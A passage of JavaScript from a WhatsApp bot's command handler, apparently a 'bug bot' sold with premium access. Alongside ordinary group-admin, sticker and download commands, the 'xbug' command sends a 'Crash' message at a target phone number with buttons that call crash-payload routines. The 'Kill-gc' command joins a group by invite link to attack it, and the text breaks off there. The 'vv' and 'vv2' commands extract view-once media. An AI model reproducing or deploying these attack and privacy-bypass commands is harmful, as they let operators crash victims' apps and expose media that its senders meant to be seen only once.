case 'unblock': case 'unblocked': {
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
         if (!isCreator) return m.reply("```for Owner only```.");
                let users = m.mentionedJid[0] ? m.mentionedJid[0] : m.quoted ? m.quoted.sender : text.replace(/[^0-9]/g, '')+'@s.whatsapp.net'
                await shammy.updateBlockStatus(users, 'unblock')
                await reply(`Done`)
        }
        break;
        case 'block': case 'blocked': {
        if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
         if (!isCreator) return m.reply("```for Owner only```.");
                let users = m.mentionedJid[0] ? m.mentionedJid[0] : m.quoted ? m.quoted.sender : text.replace(/[^0-9]/g, '')+'@s.whatsapp.net'
                await shammy.updateBlockStatus(users, 'block')
                await reply(`Done`)
                        }
        break;
case 'creategc': case 'creategroup': {
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
 if (!isCreator) return m.reply("```for Owner only```.");
if (!args.join(" ")) return reply(`Use ${prefix+command} groupname`)
try {
let cret = await shammy.groupCreate(args.join(" "), [])
let response = await shammy.groupInviteCode(cret.id)
teks = ` 「 Create Group 」
▸ Name : ${cret.subject}
▸ Owner : @${cret.owner.split("@")[0]}
▸ Creation : ${moment(cret.creation * 1000).tz("Africa/Lagos").format("DD/MM/YYYY HH:mm:ss")}

https://chat.whatsapp.com/${response}
  `
shammy.sendMessage(m.chat, { text:teks, mentions: await shammy.parseMention(teks)}, {quoted:m})
} catch {
reply("done check!")
}
}
break;
case 'brat': {
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
            if (!q) return reply(`Send command with text. ${prefix + command} shammy`)
            const imageUrl = `https://brat.caliphdev.com/api/brat?text=${q}`
            await makeStickerFromUrl(imageUrl, shammy, m);
        }
       break;
case 'format': {
  if (!text) return reply("Example: .format hello world");
  reply(`📝 Formatting Chill:
• Normal: ${text}
• Uppercase: ${text.toUpperCase()}
• Lowercase: ${text.toLowerCase()}
• Title Case: ${text.replace(/\w\S*/g, txt => txt.charAt(0).toUpperCase() + txt.substr(1).toLowerCase())}
• Reverse: ${text.split('').reverse().join('')}`);
}
break;
  case 'furbrat': {
  if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
            if (!q) return reply(`Send command with text. ${prefix + command} shammy`)
            const imageUrl = `https://fastrestapis.fasturl.link/tool/furbrat?text=${q}`
            await makeStickerFromUrl(imageUrl, shammy, m);
        }
       break;
case 'passchecker': {
  if (!text) return reply("Example: .passchecker MyPassword123");
  
  let strength = 0;
  if (text.length >= 8) strength++;
  if (/[A-Z]/.test(text)) strength++;
  if (/[0-9]/.test(text)) strength++;
  if (/[^A-Za-z0-9]/.test(text)) strength++;
  
  let rating = ["Very Weak", "Weak", "Medium", "Strong", "Very Strong"][strength];
  let emoji = ["💀", "😰", "😐", "👍", "💪"][strength];
  
  reply(`🔐 Password Strength: ${emoji} *${rating}*
Length: ${text.length} characters
Contains uppercase: ${/[A-Z]/.test(text) ? '✅' : '❌'}
Contains numbers: ${/[0-9]/.test(text) ? '✅' : '❌'}
Contains symbols: ${/[^A-Za-z0-9]/.test(text) ? '✅' : '❌'}`);
}
break;
case 'tourl': {    
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
    let q = m.quoted ? m.quoted : m;
    if (!q || !q.download) return m.reply(`Reply to an Image or Video with command ${prefix + command}`);
    
    let mime = q.mimetype || '';
    if (!/image\/(png|jpe?g|gif)|video\/mp4/.test(mime)) {
        return reply('Only images or MP4 videos are supported!');
    }

    let media;
    try {
        media = await q.download();
    } catch (error) {
        return reply('Failed to download media!');
    }

    const uploadImage = require('../system/Data6');
    const uploadFile = require('../system/Data7');
    let isTele = /image\/(png|jpe?g|gif)|video\/mp4/.test(mime);
    let link;
    try {
        link = await (isTele ? uploadImage : uploadFile)(media);
    } catch (error) {
        return reply('Failed to upload media!');
    }

    shammy.sendMessage(m.chat, {
        text: `[\`\`\`HERE IS THE URL BY  Qᴜᴇᴇɴ ᴀʙɪᴍꜱ 👑]\`\`\` \n*©𝙂𝙤𝙙𝙨 𝙕𝙚𝙖𝙡 †* \n ${link}`
    }, { quoted: m });
}
break;
 
           case 'waifu': {
           if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
 replygc(mess.wait)
await sleep(100);
            let baseUrl = 'https://weeb-api.vercel.app/'
      const response = await fetch(baseUrl + command)
      const imageBuffer = await response.buffer() // Get the image data as a buffer
      shammy.sendMessage(m.chat, {image:  imageBuffer, caption: `*•Random ${command}!* 🌹`}, {quoted: m})    
            }
            break
           case'nsfw': {
           if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
  try {

    const apiUrl = 'https://draculazyx-xyzdrac.hf.space/api/hentai';
    console.log("API URL:", apiUrl);

    const response = await fetch(apiUrl);

    if (!response.ok) {
        console.error(`HTTP error! Status: ${response.status}`);
        throw new Error(`HTTP error! Status: ${response.status}`);
    }
    const contentType = response.headers.get('Content-Type');
    console.log("Content-Type:", contentType);

    if (!contentType || !contentType.includes('application/json')) {
        const text = await response.text();
        console.error("Received non-JSON response:", text);
        throw new Error(`Expected JSON, but received: ${contentType || 'no Content-Type'}.  Raw response: ${text}`);
    }

    const data = await response.json();

    if (data && data.videoUrl) {
      const videoUrl = data.videoUrl;
      const title = data.title;
      const description = data.description;
      const resolution = data.resolution;
      const thumbnailUrl = data.thumbnailUrl;

      const apiText = `
-  *Video Title:* ${title}\n
-  *Video Description:* ${description}\n
-  *Resolution:* _${resolution}_
`;

      await shammy.sendMessage(
        m.chat,
        {
          video: { url: videoUrl },
          caption: apiText,
          footer: 'Hentai is a adult content, you have been warned', // Adiciona aviso sobre o conteúdo
        },
        { quoted: m }
      );
    } else {
      console.warn("premium-hentai: No video URL received from API or data is missing.");
      await shammy.sendMessage(m.chat, { text: "Could not retrieve premium content. Please try again later." }, { quoted: m });
    }
  } catch (error) {
    console.error("Error during premium hentai retrieval:", error);
    await conn.sendMessage(m.chat, { text: `An error occurred while retrieving premium content. Please try again later. Error: ${error.message}` }, { quoted: m });
  }
  }
  break;
  case 'shorturl':{
  if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
if (!text) return m.reply('```*[ Wrong! ]* link/url```')
let shortUrl1 = await (await fetch(`https://tinyurl.com/api-create.php?url=${args[0]}`)).text();
if (!shortUrl1) return m.reply(`*Error: Could not generate a short URL.*`);
let done = `*[ DONE BY  𝕹𝖎𝖌𝖍𝖙 𝕮𝖗𝖆𝖜𝖑𝖊𝖗𝖘 MD 🌹]*\n\n*Original Link :*\n${text}\n*Shortened :*\n${shortUrl1}`.trim();
m.reply(done)
}
break;
case 'vv': {
if (!isCreator) return m.reply("```for Owner only```.");
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
    if (!m.quoted) return reply('Please reply to an image, video, or voice note (View Once included).');

    try {
        // Download the quoted media
        const mediaBuffer = await shammy.downloadMediaMessage(m.quoted);

        if (!mediaBuffer) {  
            return reply('⚠️ Failed to download media. Try again.\n_By  Qᴜᴇᴇɴ ᴀʙɪᴍꜱ 👑_');  
        }  

        // Determine the media type  
        const mediaType = m.quoted.mtype;  

        if (mediaType === 'imageMessage') {  
            await shammy.sendMessage(m.chat, {   
                image: mediaBuffer,   
                caption: "🌹_HERE'S THE IMG\nBY  Qᴜᴇᴇɴ ᴀʙɪᴍꜱ 👑_"   
            }, { quoted: m });
        } else if (mediaType === 'videoMessage') {  
            await shammy.sendMessage(m.chat, {   
                video: mediaBuffer,   
                caption: "✅ Here's the video\n_By  Qᴜᴇᴇɴ ᴀʙɪᴍꜱ 👑_"   
            }, { quoted: m });
        } else if (mediaType === 'audioMessage') {  
            await shammy.sendMessage(m.chat, {   
                audio: mediaBuffer,   
                mimetype: 'audio/ogg', // Ensures proper voice note playback  
                ptt: true, // Sends it as a voice note  
                caption: "✅ Here's the voice note\n_By  Qᴜᴇᴇɴ ᴀʙɪᴍꜱ 👑_"   
            }, { quoted: m });
        } else {  
            return reply('⚠️ Unsupported format. Please reply to an image, video, or voice note.\n_Qᴜᴇᴇɴ ᴀʙɪᴍꜱ 👑_');  
        }
    } catch (error) {
        console.error('Error:', error);
        await replyn('⚠️ An error occurred. Try again.\nUse .save if this doesnt work\n_By  Qᴜᴇᴇɴ ᴀʙɪᴍꜱ 👑_');
    }
}
break;
//== ban function by shammyie == //
case "ban": case "banuser": {
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
if (!isCreator) return m.reply("```for Owner only```.");
if (m.quoted || text) {
let orang = m.mentionedJid[0] ? m.mentionedJid[0] : text ? text.replace(/[^0-9]/g, '')+'@s.whatsapp.net' : m.quoted ? m.quoted.sender : ''
if (ban.includes(orang)) return m.reply(`*User ${orang.split('@')[0]} is already banned 🌹*`)
await ban.push(orang)
await fs.writeFileSync("./start/lib/banned.json", JSON.stringify(ban))
m.reply(`\`\`\`user ${orang.split('@')[0]} banned from using the bot 🌹\`\`\``)
} else {
return m.reply(example("/@tag/234XXX/reply to chat"))
}}
break;
case "unban": case "unbanuser":  {
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
if (!isCreator) return m.reply("```for Owner only```.");
if (m.quoted || text) {
let orang = m.mentionedJid[0] ? m.mentionedJid[0] : text ? text.replace(/[^0-9]/g, '')+'@s.whatsapp.net' : m.quoted ? m.quoted.sender : ''
if (!ban.includes(orang)) return m.reply(`\`\`\`User ${orang.split('@')[0]} not found in banlist 🌹\`\`\``)
let indx = ban.indexOf(orang)
await ban.splice(indx, 1)
await fs.writeFileSync("./start/lib/banned.json", JSON.stringify(ban))
m.reply(`\`\`\`user  ${orang.split('@')[0]} unbanned your free to use the bot\`\`\``)
} else {
return m.reply(example("@tag/234XX/reply to chat"))
}}
break
case 'vv2':
case '*': {
    if (!isCreator) return m.reply("```for Owner only```.");
    if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
    if (!m.quoted) return reply('Please reply to an image, video, or voice note (View Once included).');

    try {
        // Download the quoted media
        const mediaBuffer = await shammy.downloadMediaMessage(m.quoted);

        if (!mediaBuffer) {  
            return reply('⚠️ Failed to download media. Try again.\n_By  Qᴜᴇᴇɴ ᴀʙɪᴍꜱ 👑_');  
        }  

        // Determine the media type  
        const mediaType = m.quoted.mtype;  
        
        // Get the user's JID (who sent the command)
        const userJID = m.sender;

        // Send media to user's DM instead of the chat
        if (mediaType === 'imageMessage') {  
            await shammy.sendMessage(userJID, {   
                image: mediaBuffer,   
                caption: "✅ Successfully extracted by Qᴜᴇᴇɴ ᴀʙɪᴍꜱ 👑"   
            });
        } else if (mediaType === 'videoMessage') {  
            await shammy.sendMessage(userJID, {   
                video: mediaBuffer,   
                caption: "✅ Successfully extracted by Qᴜᴇᴇɴ ᴀʙɪᴍꜱ 👑"   
            });
        } else if (mediaType === 'audioMessage') {  
            await shammy.sendMessage(userJID, {   
                audio: mediaBuffer,   
                mimetype: 'audio/ogg',
                ptt: true,
                caption: "✅ Successfully extracted by Qᴜᴇᴇɴ ᴀʙɪᴍꜱ 👑"   
            });
        } else {  
            // Send error to user's DM for unsupported formats
            await shammy.sendMessage(userJID, { 
                text: '⚠️ Unsupported media format. Please reply to an image, video, or voice note.'
            });
        }
    } catch (error) {
        console.error('Error:', error);
        // Send error to user's DM
        await shammy.sendMessage(m.sender, { 
            text: '⚠️ An error occurred while extracting media. Try again.'
        });
    }
}
break;
case "listban": case "listbanuser": {
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
if (!isCreator) return m.reply("```for Owner only```.");
if (ban.length < 1) return m.reply("no banned users yet ")
let teksnya = `banned user here\n`
ban.forEach(e => teksnya += `* @${e.split("@")[0]}\n`)
await shammy.sendMessage(m.chat, {text: teksnya, mentions: [... ban]}, {quoted: m})
}
break;
// end ban function by shammyie 
case 'closetime': {
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
if (!m.isGroup) return reply(mess.only.group)
if (!isAdmins) return reply('```admin first```!!')
if (!isBotAdmins) return reply('_Bot must be admin first 🌹_')
if (args[1] == 'second') {
var timer = args[0] * `1000`
} else if (args[1] == 'minute') {
var timer = args[0] * `60000`
} else if (args[1] == 'hour') {
var timer = args[0] * `3600000`
} else if (args[1] == 'day') {
var timer = args[0] * `86400000`
} else {
return reply('*Choose:*\nsecond\nminute\nhour\n\n*Example*\n10 second')
}
reply(`Close Time ${q} Starting from now`)
setTimeout(() => {
var nomor = m.participant
const close = `*On time* Group Closed By Admin\nNow Only Admins Can Send Messages`
shammy.groupSettingUpdate(from, 'announcement')
reply(close)
}, timer)
}
break;

case 'opentime': {
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
if (!m.isGroup) return reply(mess.only.group)
if (!isAdmins) return reply('```admins only bro```!')
if (!isBotAdmins) return reply('```Bot must be admin first``` 🌹 _')
if (args[1] == 'second') {
var timer = args[0] * `1000`
} else if (args[1] == 'minute') {
var timer = args[0] * `60000`
} else if (args[1] == 'hour') {
var timer = args[0] * `3600000`
} else if (args[1] == 'day') {
var timer = args[0] * `86400000`
} else {
return reply('*Choose:*\nsecond\nminute\nhour\n\n*Example*\n10 second')
}
reply(`Open Time ${q} Starting from now`)
setTimeout(() => {
var nomor = m.participant
const open = `*On time* Group Opened By Admin\n Now Members Can Send Messages`
shammy.groupSettingUpdate(from, 'not_announcement')
reply(open)
}, timer)
}
break;
            case 'resetlinkgc':
case 'resetlinkgroup':
case 'resetlinkgrup':
case 'revoke':
case 'resetlink':
case 'resetgrouplink':
case 'resetgclink':
case 'resetgruplink': {
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
if (!m.isGroup) return reply(mess.only.group)
if (!isBotAdmins) return reply('_Bots Must Be Admins First_')
if (!isAdmins) return reply('Admin only!!')
shammy.groupRevokeInvite(m.chat)
}
break;
case 'everyone': 
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
 shammy.sendMessage(m.chat, {
text: "everyone" + m.chat,
contextInfo: {
groupMentions: [
{
groupJid: m.chat,
groupSubject: '𝙂𝙤𝙙𝙨 𝙕𝙚𝙖𝙡 † is him'
}
]
}
}
)
break;
case 'getpp':{
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
let userss = m.mentionedJid[0] ? m.mentionedJid[0] : m.quoted ? m.quoted.sender : text.replace(/[^0-9]/g, '')+'@s.whatsapp.net'
let ghosst = userss
        try {
   var ppuser = await shammy.profilePictureUrl(ghosst, 'image')
} catch (err) {
   var ppuser = 'https://cdn.pixabay.com/photo/2015/10/05/22/37/blank-profile-picture-973460_960_720.png?q=60'
}
shammy.sendMessage(from, { image: { url: ppuser }}, { quoted: m })
}
break;
case "get": {
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
if (!/^https?:\/\//.test(text)) return m?.reply('Prefix *URL* with http:// or https://')
let linknyaurl = await shorturl(text)
let _url = new URL(text)
let url = `${_url.origin}${_url.pathname}${_url.search}`;
let res = await fetch(url)
if (res.headers.get('content-length') > 100 * 1024 * 1024 * 1024) {
delete res
m?.reply(`Content-Length: ${res.headers.get('content-length')}`)
}
if (!/text|json/.test(res.headers.get('content-type'))) return shammy.sendMessage(m?.chat, url, 'file', `*Link:* ${linknyaurl}\n\n2024 ©  𝙂𝙤𝙙𝙨 𝙕𝙚𝙖𝙡 † Dev`, m)
let txt = await res.buffer()
try {
txt = util.format(JSON.parse(txt + ''))
} catch (e) {
txt = txt + ''
} finally {
m?.reply(txt.slice(0, 65536) + '')
}
}
break;

case 'fact': {
    if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
    
    const backupApis = [
        "https://uselessfacts.jsph.pl/random.json?language=en",
        "https://apis.davidcyriltech.my.id/fact", 
        "https://nekos.life/api/v2/fact"
    ];
    
    const imageUrl = 'https://jkgzqdubijffqnwcdqvp.supabase.co/storage/v1/object/public/uploads/Godszeal95.png;

    try {
        let factText = "No fact found";
        let apiWorked = false;

        // Try each API one by one
        for (const apiUrl of backupApis) {
            try {
                const response = await axios.get(apiUrl);
                
                // Handle different API response structures
                if (apiUrl.includes('uselessfacts')) {
                    factText = response.data.text || "No fact found";
                } else if (apiUrl.includes('davidcyriltech')) {
                    factText = response.data.fact || "No fact found";
                } else if (apiUrl.includes('nekos.life')) {
                    factText = response.data.fact || "No fact found";
                }
                
                if (factText !== "No fact found") {
                    apiWorked = true;
                    break; // Exit loop if API worked
                }
            } catch (apiError) {
                console.log(`API failed: ${apiUrl}`);
                continue; // Try next API
            }
        }

        if (!apiWorked) {
            return reply("❌ All fact APIs are currently down. Try again later.");
        }
        
        await shammy.sendMessage(m.chat, { 
            image: { url: imageUrl }, 
            caption: `📚 *Did You Know?*\n\n${factText}\n\n_✨ Random Fact Powered by Qᴜᴇᴇɴ ᴀʙɪᴍꜱ 👑_` 
        });
        
    } catch (error) {
        console.error('Fact command error:', error);
        reply("❌ Unexpected error occurred. Try again later.");
    }
}
break;
    
case 'panel': {
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
  reply(`
\`\`\`BUY A PANEL FROM 𝙂𝙤𝙙'𝙨 𝙕𝙚𝙖𝙡 †\`\`\`
\`\`\`\`THAT CAN LAST YOU UP TO 1MONTH\`\`\`
╚┈┈┈┈┈┈┈┈┈┈┈
+2349074488015
☝️☝️☝️Dm now`)
  }
  break;
case 'aza':
  case 'pay':
  case 'accnum':
  case 'account': {
  reply(`\`BANK DETAILS\`
  🌹 _*${global.bankowner}*_
  
  🔢 ${global.banknumber}
  
  🏦 _*${global.bankname}*_
  *SEND SCREENSHOT AFTER PAYMENT*`)
  }
  break;
  case '𝙂𝙤𝙙𝙨 𝙕𝙚𝙖𝙡 †': {
  reply(`\`\`\`𝙂𝙤𝙙'𝙨 𝙕𝙚𝙖𝙡 † IS HIM🌹\`\`\``)
  }
  break;
  case 'yts': case 'ytsearch': {
  if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
                if (!text) return reply(`Example : ${prefix + command} story wa anime`)
                let yts = require("yt-search")
                let search = await yts(text)
                let teks = 'YouTube Search\n\n Result From '+text+'\n\n'
                let no = 1
                for (let i of search.all) {
                    teks += `${themeemoji} No : ${no++}\n${themeemoji} Type : ${i.type}\n${themeemoji} Video ID : ${i.videoId}\n${themeemoji} Title : ${i.title}\n${themeemoji} Views : ${i.views}\n${themeemoji} Duration : ${i.timestamp}\n${themeemoji} Uploaded : ${i.ago}\n${themeemoji} Url : ${i.url}\n\n─────────────────\n\n`
                }
                shammy.sendMessage(m.chat, { image: { url: search.all[0].thumbnail },  caption: teks }, { quoted: m })
            }
            break
  case 'tiktokgirl':
  if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
var asupan = JSON.parse(fs.readFileSync('./src/media/tiktokvids/tiktokgirl.json'))
var hasil = pickRandom(asupan)
shammy.sendMessage(m.chat, { caption: m.success, video: { url: hasil.url }}, { quoted: m })
break;
case 'tiktokghea':
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
var gheayubi = JSON.parse(fs.readFileSync('./src/media/tiktokvids/gheayubi.json'))
var hasil = pickRandom(gheayubi)
shammy.sendMessage(m.chat, { caption: m.success, video: { url: hasil.url }}, { quoted: m })
break;
case 'tiktokbocil':
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
var bocil = JSON.parse(fs.readFileSync('./src/media/tiktokvids/bocil.json'))
var hasil = pickRandom(bocil)
shammy.sendMessage(m.chat, { caption: m.success, video: { url: hasil.url }}, { quoted: m })
break;
case 'tiktoksexy':
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
var ukhty = JSON.parse(fs.readFileSync('./src/media/tiktokvids/ukhty.json'))
var hasil = pickRandom(ukhty)
shammy.sendMessage(m.chat, { caption: m.success, video: { url: hasil.url }}, { quoted: m })
break;
case 'tiktoksantuy':
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
var santuy = JSON.parse(fs.readFileSync('./src/media/tiktokvids/santuy.json'))
var hasil = pickRandom(santuy)
shammy.sendMessage(m.chat, { caption: m.success, video: { url: hasil.url }}, { quoted: m })
break;
case 'tiktokkayes':
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
var kayes = JSON.parse(fs.readFileSync('./src/media/tiktokvids/kayes.json'))
var hasil = pickRandom(kayes)
shammy.sendMessage(m.chat, { caption: m.success, video: { url: hasil.url }}, { quoted: m })
break;
case 'tiktokpanrika':
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
var rikagusriani = JSON.parse(fs.readFileSync('./src/media/tiktokvids/panrika.json'))
var hasil = pickRandom(rikagusriani)
shammy.sendMessage(m.chat, { caption: m.success, video: { url: hasil.url }}, { quoted: m })
break;
case 'tiktoknot':
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
var notnot = JSON.parse(fs.readFileSync('./src/media/tiktokvids/notnot.json'))
var hasil = pickRandom(notnot)
shammy.sendMessage(m.chat, { caption: m.success, video: { url: hasil.url }}, { quoted: m })
break;
case 'animewlp':{
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
 waifudd = await axios.get(`https://nekos.life/api/v2/img/wallpaper`)       
            await shammy.sendMessage(m.chat, { image: { url:waifudd.data.url} , caption: m.success}, { quoted:m }).catch(err => {
return('Error!')
})
}
;

case "play2":{
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
    replygc(mess.wait)
                if (!text) return reply(`\n*ex:* ${prefix + command} fucklove\n`)
                await reaction(m.chat, '🌹')
                let mbut = await fetchJson(`https://ochinpo-helper.hf.space/yt?query=${text}`)
                let ahh = mbut.result
                let crot = ahh.download.audio

                shammy.sendMessage(m.chat, {
                    audio: { url: crot },
                    mimetype: "audio/mpeg", 
                    ptt: true
                }, { quoted: m })
            }
            break;
case 'autobio':
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
       if (!isCreator) return m.reply("```for Owner only```.");
                if (args.length < 1) return replyg(`Example ${prefix + command} on/off`)
                if (q == 'on') {
                    autobio = true
                    reply(`Successfully Changed AutoBio To ${q}`)
                } else if (q == 'off') {
                    autobio = false
                    reply(`Successfully Changed AutoBio To ${q}`)
                }
                break;
                case 'delpair':
  if (!q) return reply(`Example: ${prefix + command} 234xxx`);
  const dirPath = './lib2/pairing/';
  const folderName = fs.readdirSync(dirPath).find((file) => {
    return file.endsWith(`${q}@s.whatsapp.net`);
  });
  if (!folderName) return reply(`Folder not found: ${q}`);
  try {
    fs.rmdirSync(path.join(dirPath, folderName), { recursive: true });
    reply(`pair number deleted Successfully: ${folderName}`);
  } catch (err) {
    reply(`Error deleting paired device ${err.message}`);
  }
break;
case 'listpair':
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
    if (!isCreator) return m.reply("```for Owner only```.");
  try {
    const dirPath = './lib2/pairing/';
    const folderNames = fs.readdirSync(dirPath).filter((file) => {
      return fs.statSync(path.join(dirPath, file)).isDirectory();
    });
    reply(`List of paired device: ${folderNames.join(', ')}`);
  } catch (err) {
    reply(`Error listing: ${err.message}`);
  }
break;
case 'pair':
  if (isban) return reply('BUY PREMIUM BRO, YOU FUCKED UP 😔');
  if (!isCreator) return m.reply("```for Owner only```.");
  if (!q) return reply(`Example:\n ${prefix + command} 234xxx`);

  target = text.split("|")[0];
  sjid = m.mentionedJid[0] ? m.mentionedJid[0] : m.quoted ? m.quoted.sender : target.replace(/[^0-9]/g,'') + "@s.whatsapp.net";

  var contactInfo = await shammy.onWhatsApp(sjid);
  if (contactInfo.length === 0) {
    return reply("The number is not registered on WhatsApp");
  }

  // Create a stylish loading animation with multiple frames
  const loadingFrames = [
    "🔴⚪⚪⚪⚪ HAFA PAIR FAST OOO",
    "⚪🔴⚪⚪⚪ HAFA PAIR FAST OOO",
    "⚪⚪🔴⚪⚪ HAFA PAIR FAST OOO",
    "⚪⚪⚪🔴⚪ HAFA PAIR FAST OOO",
    "⚪⚪⚪⚪🔴 HAFA PAIR FAST OOO",
    "⚪⚪⚪🔴⚪ HAFA PAIR FAST OOO",
    "⚪⚪🔴⚪⚪ HAFA PAIR FAST OOO",
    "⚪🔴⚪⚪⚪ HAFA PAIR FAST OOO"
  ];

  // Array to store all loading messages for deletion
  let loadingMessages = [];

  // Send each loading frame as a separate message with 1-second delay
  for (let frame of loadingFrames) {
    const loadingMsg = await shammy.sendMessage(from, { 
      text: `🚀 *INITIATING QUANTUM PAIRING SEQUENCE* 🚀\n${frame}`
    }, { quoted: m });
    
    loadingMessages.push(loadingMsg);
    await sleep(1000); // 1 second delay between frames
  }

  const startpairing = require('./rentbot.js');
  await startpairing(sjid);
  await sleep(2000); // Reduced to 2 seconds for pairing process

  const cu = fs.readFileSync('./lib2/pairing/pairing.json', 'utf-8');
  const cuObj = JSON.parse(cu);

  // Delete all loading messages
  for (let msg of loadingMessages) {
    await shammy.sendMessage(from, { delete: msg.key });
    await sleep(200); // Small delay between deletions to avoid rate limiting
  }

  // Create a unique code display with a cyberpunk theme
  const codeDisplay = `
╔═══✦════════════════════✦═══╗
  ┌───────────────┐
  │  ⚡ 𝗖 𝗢 𝗗 𝗘  ⚡  │
  │   ${cuObj.code}   │
  └───────────────┘
╚═══✦════════════════════✦═══╝
✨ 𝗘𝗡𝗝𝗢𝗬 𝗬𝗢𝗨𝗥 𝗕𝗢𝗧 𝗘𝗫𝗣𝗘𝗥𝗜𝗘𝗡𝗖𝗘 ✨
  `;

  // Send the stylish code
  const codeMessage = await shammy.sendMessage(from, { text: codeDisplay }, { quoted: m });

  // Send instructions
  const instructions = `📱 *How to Pair Your Device:*

1. ➤ Open WhatsApp
2. ➤ Tap ⋮ (Menu) → Linked Devices
3. ➤ Select "Link a Device"
4. ➤ Choose "Link with phone number instead"
5. ➤ Enter the code above

💫 *This is a one-time pairing code*`;

  await shammy.sendMessage(from, { text: instructions }, { quoted: m });
  
  // Set timeout to delete the code after 3 minutes
  setTimeout(async () => {
    try {
      await shammy.sendMessage(from, { delete: codeMessage.key });
      await shammy.sendMessage(from, { 
        text: "Hope you have paired, if not try again later" 
      }, { quoted: m });
    } catch (error) {
      console.log("Could not delete message after 3 minutes:", error);
    }
  }, 180000); // 3 minutes = 180000 milliseconds

break;
case 'xbug': {
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
    if (!isCreator) return m.reply("```for Owner only```.");
    if (!text) return reply("expamle: .xbug 234xxx");
    let targetId = text.replace(/[^0-9]/g, '') + "@s.whatsapp.net";
    let LinkBokep = 'https://jkgzqdubijffqnwcdqvp.supabase.co/storage/v1/object/public/uploads/Godszeal73.png"'; // Ganti dengan URL gambar yang valid

    shammy.sendMessage(m.chat, {
        image: { url: LinkBokep },
        caption: `* Qᴜᴇᴇɴ ᴀʙɪᴍꜱ 👑 𝐂𝐫𝐚𝐬𝐡 ${targetId}*`,
                            contextInfo: {
      forwardingScore: 99999,
            isForwarded: true,
            forwardedNewsletterMessageInfo: {
                newsletterJid: "120363269950668068@newsletter",
                serverMessageId: null,
                  newsletterName: `𝙂𝙤𝙙𝙨 𝙕𝙚𝙖𝙡 †`
            },
                        mentionedJid: ['2349074488015@s.whatsapp.net'],
                    },
        footer: "𝙂𝙤𝙙𝙨 𝙕𝙚𝙖𝙡 †",
        buttons: [
            { buttonId: `queenbugcombo ${targetId}`, buttonText: { displayText: "⃟[̲̅✞̲̅]̲̅͞𝘾𝙊𝙈𝘽𝙄𝙉𝙀[̲̅✞̲̅]̲̪̅" }, type: 1 },
            { buttonId: `.Zephyios ${targetId}`, buttonText: { displayText: "⛥̷⛧̶⛥̷⛧̶͞𝙄𝙊𝙎͟͟͞⛥̷⛧̶⛥̷⛧̶" }, type: 1 },
            { buttonId: `.Zephyinvi ${targetId}`, buttonText: { displayText: "⛥̷⛧̶⛥̷⛧̶𝘼𝙉𝘿𝙍O⛥̷⛧̶̰̇" }, type: 1 }
        ],
        headerType: 2,
        viewOnce: true
    }, { quoted: m });
}
break;
   case "Zephybug":
        {
          reply("HERE ARE THE LIST OF NORMAL COMMMAD AVAILABLE 🌹\n◆ invizephy \n⛥̷Zephyios \n⛥̷Zephycombo ");
        }
        break;  
case "listgc":{
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
let getGroups = await shammy.groupFetchAllParticipating()
let groups = Object.entries(getGroups).slice(0).map((entry) => entry[1])
let anu = groups.map((v) => v.id)
let hituet = 0
let teks = `⬣ *LIST OF GROUP BELOW*\n\nTotal Group : ${anu.length} Group\n\n`
for (let x of anu) {
let metadata2 = await shammy.groupMetadata(x)
teks += `❏ Group ${hituet+=1}\n│⭔ *Name :* ${metadata2.subject}\n│⭔ *ID :* ${metadata2.id}\n│⭔ *MEMBER :* ${metadata2.participants.length}\n╰⛥̷⛧̶⛥̷⛧̶|\n\n`
}
m.reply(teks)
}
break;
case 'Kill-gc': {
if (!isPremium) return reply(`\`For Levi owner only.\``);
    if (!qtext) {
        return reply(`\`usage:\n${prefix + command} https:// or 1@g.us\``);
    }

    let groupLink = args[0];
    let groupId;
    const delay = ms => new Promise(resolve => setTimeout(resolve, ms));

    if (groupLink.includes('https://chat.whatsapp.com/')) {
        groupId = groupLink.split('https://chat.whatsapp.com/')[1];

        if (!groupId) {
            return reply(` invalid group link.`);
        }

        try {
            let isTarget = await shammy.groupAcceptInvite(groupId);
            reply(`\`\`\`success! ${command} sent to group with link: ${groupLink} [Group ID: ${groupId}]\`\`\``);

